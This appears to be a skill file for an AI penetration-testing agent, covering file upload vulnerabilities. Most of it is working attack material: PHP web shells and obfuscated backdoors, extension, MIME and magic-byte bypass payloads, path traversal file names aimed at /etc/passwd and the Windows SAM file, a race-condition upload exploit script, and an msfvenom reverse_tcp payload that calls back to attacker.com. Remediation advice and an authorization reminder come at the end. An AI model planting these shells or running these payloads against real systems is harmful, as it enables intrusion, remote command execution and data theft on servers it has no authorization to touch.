---
name: file-upload-testing
description: "Upload: extension/MIME bypass, parsing gaps, landing a shell"
version: 1.0.0
mcps: pentest mcp, autopen
---

# File Upload Vulnerability Testing

## Overview

File upload is a common feature in web applications, but it carries a variety of security risks. This skill provides methods for detecting, exploiting, and defending against file upload vulnerabilities.

## Vulnerability Types

### 1. Unvalidated File Type

**Front-end validation only:**
```javascript
// Can be bypassed
if (!file.name.endsWith('.jpg')) {
  alert('Only image uploads are allowed');
}
```

### 2. File Content Not Validated

**Checking only the extension:**
```php
// Dangerous code
if (pathinfo($_FILES['file']['name'], PATHINFO_EXTENSION) == 'jpg') {
  move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $filename);
}
```

### 3. Path Traversal

**Unfiltered file name:**
```
filename: ../../../etc/passwd
filename: ..\..\..\windows\system32\config\sam
```

### 4. File Name Overwrite

**Predictable file names:**
```
uploads/1.jpg
uploads/2.jpg
```

## Testing Methods

### 1. Basic Detection

**Test various file types:**
- .php, .jsp, .asp, .aspx
- .php3, .php4, .php5, .phtml
- .jspx, .jspf
- .htaccess, .htpasswd

**Test double extensions:**
```
shell.php.jpg
shell.jpg.php
```

**Test letter case:**
```
shell.PHP
shell.PhP
```

### 2. Content-Type Bypass

**Modifying the Content-Type:**
```
Content-Type: image/jpeg
# But the file content is PHP code
```

**Magic Bytes:**
```php
// Prepend an image header before the PHP code
GIF89a<?php phpinfo(); ?>
```

### 3. Parsing Vulnerabilities

**Apache parsing vulnerability:**
```
shell.php.xxx  # Apache may parse it as PHP
```

**IIS parsing vulnerability:**
```
shell.asp;.jpg
shell.asp:.jpg
```

**Nginx parsing vulnerability:**
```
shell.jpg%00.php
```

### 4. Race Condition

**Access the file immediately after upload:**
```python
# Upload a .php file and access it after the upload completes but before it is deleted
import requests
import threading

def upload():
    files = {'file': ('shell.php', '<?php system($_GET["cmd"]); ?>')}
    requests.post('http://target.com/upload', files=files)

def access():
    time.sleep(0.1)
    requests.get('http://target.com/uploads/shell.php?cmd=id')

threading.Thread(target=upload).start()
threading.Thread(target=access).start()
```

## Exploitation Techniques

### PHP WebShell

**Basic WebShell:**
```php
<?php system($_GET['cmd']); ?>
```

**One-liner backdoor:**
```php
<?php eval($_POST['a']); ?>
```

**Bypassing filters:**
```php
<?php
$_GET['cmd']($_POST['a']);
// Use: ?cmd=system
```

### .htaccess Exploitation

**Upload a .htaccess:**
```
AddType application/x-httpd-php .jpg
```

**Then upload shell.jpg (which is actually PHP code)**

### Image-Embedded Shell

**GIF image shell:**
```php
GIF89a
<?php
phpinfo();
?>
```

**PNG image shell:**
```bash
# Use a tool to embed PHP code into a PNG
python3 png2php.py shell.php shell.png
```

### Combined with File Inclusion

**If a file inclusion vulnerability exists:**
```
# Upload an image containing PHP code
# Then execute it via file inclusion
?file=uploads/shell.jpg
```

## Bypass Techniques

### Extension Bypass

**Double extension:**
```
shell.php.jpg
shell.php;.jpg
shell.php%00.jpg
```

**Letter case:**
```
shell.PHP
shell.PhP
```

**Special characters:**
```
shell.php.
shell.php 
shell.php%20
```

### Content-Type Bypass

**Modifying the request header:**
```
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif
```

### Magic Bytes Bypass

**Adding a file header:**
```php
// JPEG
\xFF\xD8\xFF\xE0<?php phpinfo(); ?>

// GIF
GIF89a<?php phpinfo(); ?>

// PNG
\x89\x50\x4E\x47<?php phpinfo(); ?>
```

### Code Obfuscation

**Using short tags:**
```php
<?= system($_GET['cmd']); ?>
```

**Using variables:**
```php
<?php
$a='sys';
$b='tem';
$a.$b($_GET['cmd']);
```

## Tool Usage

### Burp Suite

1. Intercept the file upload request
2. Modify the file name and content
3. Test various bypass techniques

### Upload Bypass

```bash
# Use various techniques to test file upload
python upload_bypass.py -u http://target.com/upload -f shell.php
```

### WebShell Generation

```bash
# Generate various WebShells
msfvenom -p php/meterpreter/reverse_tcp LHOST=attacker.com LPORT=4444 -f raw > shell.php
```

## Verification and Reporting

### Verification Steps

1. Confirm that a malicious file can be uploaded
2. Verify that the file can be executed
3. Assess the impact (command execution, data leakage, etc.)
4. Record a complete PoC
5. Enter confirmed vulnerabilities into the platform via the `report_finding` tool (the sole entry point for recording vulnerabilities on this platform), with fields covering location, type, severity, reproduction steps/PoC, and remediation advice

### Reporting Key Points

- Vulnerability location and upload feature
- File types that can be uploaded and how they execute
- Complete exploitation steps and PoC
- Remediation advice (file type validation, content inspection, secure storage, etc.)

## Protective Measures

### Recommended Approaches

1. **File type allowlist**
   ```python
   ALLOWED_EXTENSIONS = {'jpg', 'png', 'gif'}
   ext = filename.rsplit('.', 1)[1].lower()
   if ext not in ALLOWED_EXTENSIONS:
       raise ValueError("File type not allowed")
   ```

2. **File content validation**
   ```python
   import magic
   file_type = magic.from_buffer(file_content, mime=True)
   if not file_type.startswith('image/'):
       raise ValueError("Invalid file content")
   ```

3. **Rename the file**
   ```python
   import uuid
   filename = str(uuid.uuid4()) + '.' + ext
   ```

4. **Isolated storage**
   - Store files outside the web root directory
   - Serve them through a script proxy
   - Disable execute permissions

5. **File scanning**
   - Scan with antivirus software
   - Inspect the file content
   - Remove execute permissions

6. **Size limit**
   ```python
   MAX_SIZE = 5 * 1024 * 1024  # 5MB
   if file.size > MAX_SIZE:
       raise ValueError("File too large")
   ```

## Notes

- Only perform testing in authorized test environments
- Avoid uploading malicious files to production environments
- Clean up promptly after testing
- Be mindful of parsing differences between servers
